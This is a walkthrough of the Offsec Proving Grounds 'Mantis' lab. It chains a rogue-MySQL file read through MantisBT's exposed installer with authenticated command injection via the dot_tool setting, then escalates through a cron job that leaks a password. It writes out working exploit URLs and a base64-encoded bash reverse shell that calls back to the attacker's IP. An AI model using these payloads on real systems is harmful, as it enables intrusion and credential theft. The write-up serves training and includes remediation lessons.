---
layout: post
title: "Offsec Proving Grounds - Mantis Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-07-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, mantisbt, cve-2017-12419, rogue-mysql, file-read, cve-2019-15715, rce, cron]
img: ":2026-07-01-mantis/Pasted-image-20260701194239.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Mantis — Proving Grounds

**Difficulty:** Intermediate
**OS:** Linux (Ubuntu)
**Tags:** MantisBT, CVE-2017-12419, CVE-2019-15715, rogue MySQL, file read, config injection, RCE, cron credential leak, sudo

---

## Overview

Mantis is a Linux machine built around a multi-stage chain through a poorly secured MantisBT installation. The attack
path starts with an exposed installer endpoint that can be weaponized to redirect the application's database connection
to an attacker-controlled rogue MySQL server — which the MySQL protocol then uses to pull arbitrary files off the
target. That file-read primitive yields the application's database credentials, which in turn give access to a crackable
admin password hash, and ultimately to authenticated RCE via a second vulnerability in the same application.
Post-exploitation pivots on a cron job that leaks a database password in plaintext on the process table, giving us a
user with unrestricted sudo access. The box rewards methodical enumeration and an understanding of how database client
protocols can be abused — not just as a means to reach the database, but as a file-exfiltration channel.

---

## Reconnaissance

### Port Scan

```bash
export ip=192.168.137.204
```

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

Two ports came back open — an Apache web server and an exposed MariaDB instance. The database being reachable from the
outside is immediately worth noting: it's either intentional and locked down, or a misconfiguration we can leverage.

| Port | Service       | Version                |
| ---- | ------------- | ---------------------- |
| 80   | HTTP          | Apache 2.4.41 (Ubuntu) |
| 3306 | MySQL/MariaDB | MariaDB 10.3.34        |

### Web / Service Enumeration

I started with a quick poke at MariaDB directly, trying unauthenticated and common default credentials:

```bash
mysql -h $ip -u root --password='' --skip-ssl
mysql -h $ip -u root --password='root' --skip-ssl
```

Both returned access denied. The `--skip-ssl` flag is required here because MariaDB on this host doesn't support TLS
negotiation — without it, the client handshake fails before authentication. Dead end for now, but the port is useful
context.

The web root on port 80 was a generic Bootstrap template with no content — a placeholder landing page.

![:img](:2026-07-01-mantis/Pasted-image-20260701194239.png)

I navigated to `/bugtracker/` and found MantisBT 2.5.2 running and redirecting to `login_page.php`.

![:img](:2026-07-01-mantis/Pasted-image-20260701194316.png)

![:img](:2026-07-01-mantis/Pasted-image-20260701194500.png)

I tried the documented default credentials `administrator:root` — access denied.

![:img](:2026-07-01-mantis/Pasted-image-20260701195844.png)

With the login blocked, I turned to directory brute-forcing to map the application's structure:

```bash
gobuster dir -u http://$ip/bugtracker -w /usr/share/wordlists/dirb/common.txt -t 5
```

**Findings:**

- `/admin/` — administrative utilities, including `install.php`
- `/api/` — REST API endpoint
- `/config/` — configuration files directory (readable?)
- `/core/` — application core files
- `/plugins/` — plugin directory

![:img](:2026-07-01-mantis/Pasted-image-20260701201548.png)

![:img](:2026-07-01-mantis/Pasted-image-20260701201837.png)

![:img](:2026-07-01-mantis/Pasted-image-20260701201753.png)

![:img](:2026-07-01-mantis/Pasted-image-20260701201927.png)

The `/admin/install.php` endpoint stood out immediately. The MantisBT installer is meant to be run once during initial
setup and then either removed or access-restricted. Leaving it exposed on a production instance is a significant
misconfiguration — and it turns out to be the entry point for CVE-2017-12419.

![:img](:2026-07-01-mantis/Pasted-image-20260701201953.png)

---

## Vulnerability Identification

Two vulnerabilities chain together here to get from unauthenticated web visitor to remote code execution.

### CVE-2017-12419 — Arbitrary File Read via Rogue MySQL Server

MantisBT's `install.php` accepts a user-supplied hostname for the database connection during the installation workflow.
Because the installer doesn't validate or restrict this parameter, an attacker can point it at a server they control.
This matters because of how the MySQL protocol works: when a client issues a `LOAD DATA LOCAL INFILE` query, it is
actually the *server* that decides which file on the client's filesystem to read — the server sends the filename in its
response, and the client reads it and sends the contents back. A rogue MySQL server exploits this to request any file
the web server process can read, turning a misconfigured installer into an arbitrary file-read primitive. This is
documented in the MantisBT bug tracker and was assigned CVE-2017-12419.

### CVE-2019-15715 — Authenticated RCE via `dot_tool` Config Injection

Once we have valid admin credentials (obtained by reading the database config and cracking the admin hash), MantisBT
2.5.2 allows an authenticated administrator to set arbitrary values for configuration fields — including `dot_tool`,
which is the path to the Graphviz `dot` binary used to render relationship graphs. There is no validation that the value
is actually a path to a binary. If `relationship_graph_enable` is set to `1`, visiting `workflow_graph_img.php` causes
the application to execute whatever string is stored in `dot_tool` through a shell call. This is a textbook command
injection via insecure configuration persistence — the application trusts administrator-supplied strings as executable
commands.

These two are sometimes combined and referenced as EDB-48818.

---

## Exploitation

### Step 1: Rogue MySQL Server — File Read via CVE-2017-12419

The exploit tool I used is a PHP implementation of a rogue MySQL server:
[roguemysql.php by allyshka](https://github.com/allyshka/Rogue-MySql-Server/blob/master/roguemysql.php). It listens on
port 3306, completes the MySQL handshake with any connecting client, then instructs that client to read a local file and
send it back.

I started the rogue server on my attacking machine and then triggered the installer to connect to it by navigating to:

```text
http://192.168.137.204/bugtracker/admin/install.php?install=3&hostname=192.168.45.235
```

The `install=3` parameter advances the installer to the database connection step. The `hostname` parameter is what the
installer passes to its database connection call — pointing it at my IP routes the connection to my rogue server instead
of the real MariaDB instance.

```bash
php roguemysql.php
```

```text
Enter filename to get [/etc/passwd] > /etc/passwd
[.] Waiting for connection on 0.0.0.0:3306
[+] Connection from 192.168.137.204:34062 - greet... auth ok... some shit ok... want file...
[+] /etc/passwd from 192.168.137.204:34062:
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
mantis:x:1000:1000::/home/mantis:/bin/bash
```

![:img](:2026-07-01-mantis/Pasted-image-20260701203650.png)

The `/etc/passwd` read confirmed the exploit works and identified the local user `mantis` (UID 1000). More importantly,
I now knew the file-read works as `www-data` — the Apache process user — so any file readable by that account is fair
game.

Notice how the output also confirmed there's no `shadow` group membership and no world-readable `/etc/shadow` — so the
immediate next target is the application's own config file, which should contain database credentials stored in
plaintext.

### Step 2: Reading `config_inc.php` for Database Credentials

MantisBT stores its database connection settings in `config/config_inc.php` relative to the application root. Given the
web root is `/var/www/html/bugtracker/`, the full path is:

```text
/var/www/html/bugtracker/config/config_inc.php
```

I ran the rogue server again and requested that path:

```bash
php roguemysql.php
# Enter filename: /var/www/html/bugtracker/config/config_inc.php
```

![:img](:2026-07-01-mantis/Pasted-image-20260701211719.png)

![:img](:2026-07-01-mantis/Pasted-image-20260701204754.png)

The config file returned the following database credentials:

- **DB user:** `root`
- **DB password:** `SuperSequelPassword`

This is significant for two reasons. First, the application is connecting to MariaDB as the database `root` user —
there's no least-privilege separation. Second, these credentials let us directly query the `mantis_user_table` to pull
all account password hashes.

### Step 3: Dumping the MantisBT User Table and Cracking the Admin Hash

With root-level MariaDB credentials, I connected directly to the database:

```bash
mysql -h $ip -u root -pSuperSequelPassword --skip-ssl
```

```sql
USE bugtracker;
SELECT username, password FROM mantis_user_table;
```

The `administrator` account's password field contained an MD5 hash. MD5 is not a password hashing function — it has no
salt and runs in microseconds on modern hardware, making it trivially crackable with any reasonable wordlist.

```bash
echo 'c7870d0b102cfb2f4916ff04e47b5c6f' > admin.hash
john --wordlist=/usr/share/wordlists/rockyou.txt --format=raw-md5 admin.hash
```

The hash cracked to: **`prayingmantis`**

We now had valid administrator credentials for the MantisBT web interface: `administrator:prayingmantis`.

### Step 4: Authenticated RCE via `dot_tool` Config Injection (CVE-2019-15715)

I logged into MantisBT as `administrator`. The attack targets the Manage Configuration section, where administrators can
set `dot_tool` to an arbitrary string that gets executed as a shell command when the relationship graph renderer is
triggered.

The payload needs to be a reverse shell. Because the configuration field is submitted via a web form and the value gets
interpolated into a shell command, quoting issues can break the payload. To avoid this, I encoded the reverse shell as
base64 and wrapped it in a decode-and-execute one-liner:

```bash
echo -n 'bash -i >& /dev/tcp/192.168.45.235/1337 0>&1' | base64
# Output: YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjIzNS8xMzM3IDA+JjE=
```

In the MantisBT admin interface, I set:

- `relationship_graph_enable` = `1` (integer, enables the graph renderer)
- `dot_tool` (string) = `echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjIzNS8xMzM3IDA+JjE= | base64 -d | /bin/bash;`

![:img](:2026-07-01-mantis/Pasted-image-20260701205221.png)

![:img](:2026-07-01-mantis/Pasted-image-20260701205811.png)

The base64 wrapper matters here. When the application passes the `dot_tool` value to a shell, any special characters in
the raw payload — the `>&`, `/dev/tcp`, spaces — can get mangled by the shell's quoting rules or the web framework's
escaping. By encoding the payload to base64 first, the string passed to the shell contains only alphanumeric characters,
`+`, `/`, and `=`, all of which survive shell expansion cleanly. The inner `base64 -d | /bin/bash` decodes and executes
it in a subshell.

I started a listener:

```bash
penelope -i tun0 -p 1337
```

Then triggered execution by visiting:

```text
http://192.168.137.204/bugtracker/workflow_graph_img.php
```

The application called the `dot_tool` value through the shell, which decoded and executed the reverse shell payload.

### Step 5: Foothold Confirmed

```text
[+] Got reverse shell from mantis~192.168.137.204-Linux-x86_64
[+] Shell upgraded successfully using /usr/bin/python3!
www-data@mantis:/var/www/html/bugtracker$ whoami
www-data
www-data@mantis:/var/www/html/bugtracker$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![:img](:2026-07-01-mantis/Pasted-image-20260701212405.png)

Shell landed as `www-data`. The PTY upgrade happened automatically via penelope using Python3. The privilege gap is
clear — we need to reach `root`, and the path through the local user `mantis` is the likely next step.

---

## Post-Exploitation

With a shell as `www-data`, I ran standard enumeration to identify escalation paths:

```bash
id && uname -a && cat /etc/passwd
find / -perm -4000 -type f 2>/dev/null
sudo -l
cat /etc/crontab
```

**Findings:**

- `sudo -l` returned nothing useful for `www-data` — no sudo entries.
- SUID scan surfaced `/usr/bin/pkexec` at version `0.105` with the SUID bit set. This is the Polkit version affected by
  CVE-2021-4034 (PwnKit). It's a valid path, but I wanted to try the intended path first.
- No world-writable cron entries in `/etc/crontab` itself.

The cron table didn't reveal anything directly, but the lack of visibility into user-level crons (`/var/spool/cron/`)
suggested I should watch the process table dynamically. That's where `pspy64` comes in.

The `local.txt` flag was readable via the rogue MySQL file-read earlier, using the path identified from `/etc/passwd`:

```text
/home/mantis/local.txt
```

**local.txt:** `4de0f6956397644e8cf725dd4753ca5f`

---

## Privilege Escalation

### 6.1 — Lateral Movement to `mantis` via Cron Credential Leak

I transferred `pspy64` to the target — it monitors `/proc` for new process creation and prints the full command line of
every new process, including arguments. Passwords passed as command-line arguments (a well-known anti-pattern) appear in
this output in plaintext.

```bash
wget http://192.168.45.235/pspy64 -O /tmp/pspy64
chmod +x /tmp/pspy64
/tmp/pspy64 -pf -i 1000
```

Within a minute, the cron job fired:

```text
2026/07/01 04:27:01 CMD: UID=1000  PID=10451  | /bin/sh -c bash /home/mantis/db_backups/backup.sh
2026/07/01 04:27:01 CMD: UID=1000  PID=10452  | bash /home/mantis/db_backups/backup.sh
2026/07/01 04:27:01 CMD: UID=1000  PID=10453  | mysqldump -u bugtracker -pBugTracker007 bugtracker
```

`UID=1000` is the `mantis` user. The `backup.sh` script calls `mysqldump` with the password passed as a command-line
flag (`-pBugTracker007`). On Linux, command-line arguments are visible to any user who can read `/proc/<pid>/cmdline` —
which is everyone by default. `pspy64` makes this trivially exploitable by polling `/proc` continuously.

The credential `BugTracker007` is the MariaDB password for the `bugtracker` database user. The question is whether
`mantis` reused it as their system account password:

```bash
su - mantis
# password: BugTracker007
```

It worked. Password reuse from the database credential to the OS account gave us a shell as `mantis`.

### 6.2 — Root via Unrestricted Sudo

```bash
sudo -l
```

```text
User mantis may run the following commands on mantis:
    (ALL : ALL) ALL
```

`(ALL : ALL) ALL` is the broadest possible sudo policy — it means `mantis` can run any command as any user, including
root, with no password restriction in practice (or with just their own password if PAM is configured). This is
essentially equivalent to being in the `wheel` group with full privilege.

```bash
sudo su
```

Root shell.

```bash
id
# uid=0(root) gid=0(root) groups=0(root)
```

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```text
mantis
root
44abc12487ad4f49be50098ee2e5a55a
```

**local.txt:** `4de0f6956397644e8cf725dd4753ca5f`
**proof.txt:** `44abc12487ad4f49be50098ee2e5a55a`

---

## What I Learned

This box clicked something into place about how protocol-level behaviour can become an exploitation primitive — the
rogue MySQL attack isn't a traditional code injection or memory corruption. It's the MySQL client protocol doing exactly
what it's designed to do, just in a context the operator didn't intend. Understanding *why* the server can request
client-side files (and why `LOAD DATA LOCAL INFILE` exists at all) made the exploit make sense rather than feeling like
magic.

**What worked well:**

- Starting with the rogue MySQL server early. Once I confirmed `install.php` was exposed, the file-read path was clear
  and executed cleanly.
- Using base64 encoding for the `dot_tool` payload. I've seen this technique mentioned before but this was the first
  time I applied it under pressure and understood why it mattered — quoting issues in web form → shell interpolation
  chains are a real obstacle.
- `pspy64` is genuinely indispensable for catching credential leaks in cron. The password was never in any config file
  reachable by `www-data` — it only existed transiently on the process table.

**What I got stuck on:**

- The MariaDB direct connection required `--skip-ssl` — not an obvious flag if you're used to MySQL defaulting to
  unencrypted connections. It cost some time to diagnose why the client was hanging.
- I initially tried to crack the MD5 hashes for the `test` and `testing` accounts before pivoting to `administrator`.
  Focusing on the highest-privilege account first would have been faster.

**Key takeaway:**

Exposed installer endpoints are not just a "delete this file" remediation item — when an installer can accept external
parameters that influence database connection handling, it can become a full file-read primitive through protocol-level
abuse. Patch the application, but also restrict what ports are exposed and where installer scripts can be reached from.

---

## References

- CVE-2017-12419 — MantisBT arbitrary file read via rogue MySQL: <https://mantisbt.org/bugs/view.php?id=23173>
- CVE-2019-15715 — MantisBT authenticated RCE via config injection: <https://www.exploit-db.com/exploits/48818>
- EDB-48818 — Combined exploit: <https://www.exploit-db.com/exploits/48818>
- Rogue MySQL Server (PHP implementation): <https://github.com/allyshka/Rogue-MySql-Server/blob/master/roguemysql.php>
- MySQL LOAD DATA LOCAL INFILE security implications:
  <https://dev.mysql.com/doc/refman/8.0/en/load-data-local-security.html>
- pspy — unprivileged Linux process snooping: <https://github.com/DominicBreuker/pspy>
- CWE-200: Exposure of Sensitive Information to an Unauthorized Actor (install.php exposure)
- CWE-78: Improper Neutralization of Special Elements used in an OS Command (dot_tool injection)
- CWE-256: Plaintext Storage of a Password (mysqldump credential in command-line argument)
